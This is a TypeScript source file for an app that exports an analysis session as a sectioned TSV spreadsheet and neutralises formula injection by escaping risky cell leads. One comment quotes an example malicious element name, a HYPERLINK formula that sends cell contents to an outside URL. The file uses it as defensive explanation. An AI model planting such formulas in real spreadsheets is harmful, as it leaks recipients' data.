// ── Spreadsheet exporter ──────────────────────────────────────────────────────
//
// Writes the current session as a tab-separated (TSV) file using the full
// ##SECTION format. Uses names to match rows and columns:
//
//   ##SESSION        — name, definition, and notes for the analysis
//   ##ELEMENTS       — name, definition, color, weight, shape, collections
//   ##COLLECTIONS    — name, definition and color per collection
//   ##QUALITIES      — label, poles, definition, weight per quality
//   ##QUALITY_SCORES — element × quality score matrix (0–1)
//
// Membership is a Collections column on ##ELEMENTS rather than a matrix of its
// own. It is binary and lives on the element, so a row of 0s and 1s would say
// the same thing as a list of names at far greater width — and a spreadsheet
// column can be edited by typing collection names, which the matrix could not.
//
// Application data (map configs, window positions, UUIDs) is intentionally
// excluded — it is not meaningful outside this session instance.
//
// The file can be re-imported via Import Spreadsheet. Any section may be
// omitted or partially edited; the importer fills missing fields with defaults.

import type { Study, Element } from '@/lib/types'

// Separates collection names inside the ##ELEMENTS Collections cell. Shared
// with the importer so one character defines the format on both sides.
export const COLLECTION_SEPARATOR = '|'

// ── Formula injection ─────────────────────────────────────────────────────────
//
// Excel, Numbers and LibreOffice treat a cell beginning '=', '+', '-' or '@' as
// a formula, not as text. Chora's own reader does not, but this file is written
// to be opened in a spreadsheet — that is the entire point of it — so an element
// named `=HYPERLINK("https://…"&A1,"Results")` becomes live code in the
// recipient's spreadsheet. The name only has to survive one hop: someone shares
// a dataset, someone else exports it and double-clicks the result.
//
// The fix is the conventional one: prefix the cell with an apostrophe, which
// every spreadsheet reads as "the rest of this is text".
//
// It has to survive a round-trip, so the apostrophe is escaped too, and the
// importer removes exactly one — and only when what follows could have needed
// escaping. That leaves a hand-authored name like "'Tis the season" alone,
// since 'T' is not a formula lead, while still restoring "'=Total" to "=Total".
// See unescapeSpreadsheetFormula in importer.ts, which must stay its inverse.
//
// Numeric columns (weights, scores) are written directly rather than through
// cell(), so a number is never given a leading apostrophe and still arrives in
// the spreadsheet as a number. Weights are non-negative, so none of them can
// begin with '-'.

const FORMULA_LEAD = /^[=+\-@]/

/** True when removing a leading apostrophe would change the value's meaning. */
export function isFormulaEscaped(value: string): boolean {
  const rest = value.slice(1)
  return value.startsWith("'") && (FORMULA_LEAD.test(rest) || rest.startsWith("'"))
}

function escapeFormula(s: string): string {
  return FORMULA_LEAD.test(s) || s.startsWith("'") ? `'${s}` : s
}

// Sanitize a plain text cell: collapse tabs and newlines to spaces, then
// neutralize anything a spreadsheet would evaluate.
function cell(s: string): string {
  return escapeFormula(s.replace(/\t/g, ' ').replace(/\r?\n/g, ' '))
}

// Wrap a text value in double-quotes, escaping any embedded quotes as "".
// Used for definition fields so they survive round-trips through Excel/Numbers.
function quoted(s: string): string {
  return `"${cell(s).replace(/"/g, '""')}"`
}

// A collection name as it is written anywhere in the file. The separator is
// stripped because a name containing one would split into two on import; doing
// it here rather than only in the membership column keeps the ##COLLECTIONS
// spelling and the ##ELEMENTS spelling identical, which is what lets the
// importer match them by name.
function collectionName(s: string): string {
  return cell(s).split(COLLECTION_SEPARATOR).join('/')
}

export function exportSpreadsheet(state: Omit<Study, 'maps'>): string {
  const { sessionMeta, elements, collections, dimensions, scores } = state
  // The sectioned format identifies rows by name. A collision would merge data.
  for (const [kind, names] of [
    ['element', elements.map(e => cell(e.name.trim()))],
    ['collection', collections.map(c => collectionName(c.name.trim()))],
    ['quality', dimensions.map(d => cell(d.label.trim()))]
  ] as const) {
    if (names.includes('') || new Set(names).size !== names.length) {
      throw new Error(`Use distinct, nonempty ${kind} names to export a spreadsheet. You can still save as .chora.`)
    }
  }
  const sections: string[] = []

  // ── ##SESSION — header row then one data row ────────────────────────────────
  sections.push([
    '##SESSION',
    'Name\tPurpose of Analysis\tNotes',
    `${cell(sessionMeta.name)}\t${cell(sessionMeta.definition)}\t${quoted(sessionMeta.notes)}`
  ].join('\n'))

  // ── ##ELEMENTS ─────────────────────────────────────────────────────────────
  // Collections are named, not id'd: the file is meant to be read and edited in
  // a spreadsheet, where a uuid is noise. Names are separated by '|' because a
  // comma is too likely to appear inside one.
  const collectionNames = new Map(collections.map(c => [c.id, collectionName(c.name)]))
  const membership = (e: Element): string =>
    e.collectionIds.map(id => collectionNames.get(id)).filter(Boolean).join(COLLECTION_SEPARATOR)

  sections.push([
    '##ELEMENTS',
    'Name\tDefinition\tColor\tWeight\tShape\tCollections',
    ...elements.map(e =>
      `${cell(e.name)}\t${quoted(e.definition)}\t${e.color}\t${e.weight}\t${e.shape}\t${membership(e)}`)
  ].join('\n'))

  // ── ##COLLECTIONS ──────────────────────────────────────────────────────────
  sections.push([
    '##COLLECTIONS',
    'Name\tDefinition\tColor',
    ...collections.map(c => `${collectionName(c.name)}\t${cell(c.definition)}\t${cell(c.color)}`)
  ].join('\n'))

  // ── ##QUALITIES ────────────────────────────────────────────────────────────
  sections.push([
    '##QUALITIES',
    'Label\tPole A\tPole B\tDefinition\tWeight',
    ...dimensions.map(d => `${cell(d.label)}\t${cell(d.poleA)}\t${cell(d.poleB)}\t${cell(d.definition)}\t${d.weight}`)
  ].join('\n'))

  // ── ##QUALITY_SCORES ───────────────────────────────────────────────────────
  {
    const header = ['', ...dimensions.map(d => cell(d.label))].join('\t')
    const rows = elements.map(el => {
      const cells = [cell(el.name)]
      for (const dim of dimensions) {
        const v = scores[el.id]?.[dim.id]
        cells.push(v !== undefined ? String(v) : '')
      }
      return cells.join('\t')
    })
    sections.push(['##QUALITY_SCORES', header, ...rows].join('\n'))
  }

  return sections.join('\n\n')
}
